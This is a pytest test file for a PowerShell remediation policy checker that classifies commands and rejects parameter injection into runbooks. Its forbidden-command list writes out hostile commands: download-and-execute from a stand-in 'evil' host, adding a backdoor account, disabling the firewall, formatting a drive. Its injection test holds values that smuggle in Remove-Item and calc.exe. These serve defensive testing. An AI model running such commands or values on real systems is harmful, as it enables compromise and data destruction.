import pytest

from assurance.errors import PolicyViolation
from assurance.remediation.catalog import RUNBOOKS
from assurance.remediation.policy import assess_command, render_script, validate_runbook_request


@pytest.mark.parametrize(
    "command",
    [
        "iex (New-Object Net.WebClient).DownloadString('http://x/a.ps1')",
        "powershell -EncodedCommand SQBFAFgA",
        "Invoke-WebRequest http://evil/x.exe -OutFile x.exe",
        "net user backdoor P@ssw0rd /add",
        "Set-NetFirewallProfile -Profile Domain -Enabled False",
        "Format-Volume -DriveLetter D",
        "Set-ExecutionPolicy Bypass -Force",
        "$p = ConvertTo-SecureString 'Hunter2!' -AsPlainText -Force",
        "reg delete HKLM\\SYSTEM\\CurrentControlSet\\Services\\Netlogon /f",
    ],
)
def test_forbidden_commands(command):
    assert assess_command(command).classification == "forbidden"


@pytest.mark.parametrize(
    "command",
    [
        "Get-Service PayrollService | Select-Object Name,Status",
        "Test-ComputerSecureChannel -Verbose; nltest /sc_verify:corp.example.com",
        "Get-WinEvent -FilterHashtable @{LogName='System'; ProviderName='Service Control Manager'} -MaxEvents 20",
        "w32tm /query /status; w32tm /stripchart /computer:dc01 /samples:3 /dataonly",
        "Resolve-DnsName -Type SRV _ldap._tcp.dc._msdcs.corp.example.com",
    ],
)
def test_read_only_commands(command):
    assert assess_command(command).classification == "read_only"


@pytest.mark.parametrize(
    "command",
    [
        "Restart-Service W3SVC",
        "Get-Service | ForEach-Object { Stop-Service $_ -Force }",
        "Get-ScheduledTask | Select-Object @{n='x';e={ Disable-ScheduledTask $_ }}",
        "$f = Get-Item C:\\temp\\a.txt; $f.Delete()",
        "$svc = Get-CimInstance Win32_Service; $svc | Invoke-CimMethod -MethodName StopService",
        "$x = Stop-Process -Name payroll",
    ],
)
def test_state_changing_commands(command):
    assert assess_command(command).classification == "state_changing"


def test_runbook_parameter_injection_rejected():
    with pytest.raises(PolicyViolation):
        validate_runbook_request("RB-SERVICE-RESTART", {"ServiceName": "W3SVC'; Remove-Item C:\\ -Recurse; '"})
    with pytest.raises(PolicyViolation):
        validate_runbook_request("RB-DNS-SET-SERVERS", {"InterfaceAlias": "Ethernet", "DnsServers": "10.0.0.1;calc.exe"})
    with pytest.raises(PolicyViolation):
        validate_runbook_request("RB-SERVICE-RESTART", {"ServiceName": "W3SVC", "Extra": "x"})
    with pytest.raises(PolicyViolation):
        validate_runbook_request("RB-NOT-IN-CATALOGUE", {})


def test_all_runbooks_render_with_examples():
    for rb in RUNBOOKS.values():
        params = {p.name: p.example for p in rb.parameters}
        _, clean = validate_runbook_request(rb.id, params)
        script = render_script(rb, clean)
        assert "{{" not in script
        assert assess_command(script).classification != "forbidden", rb.id
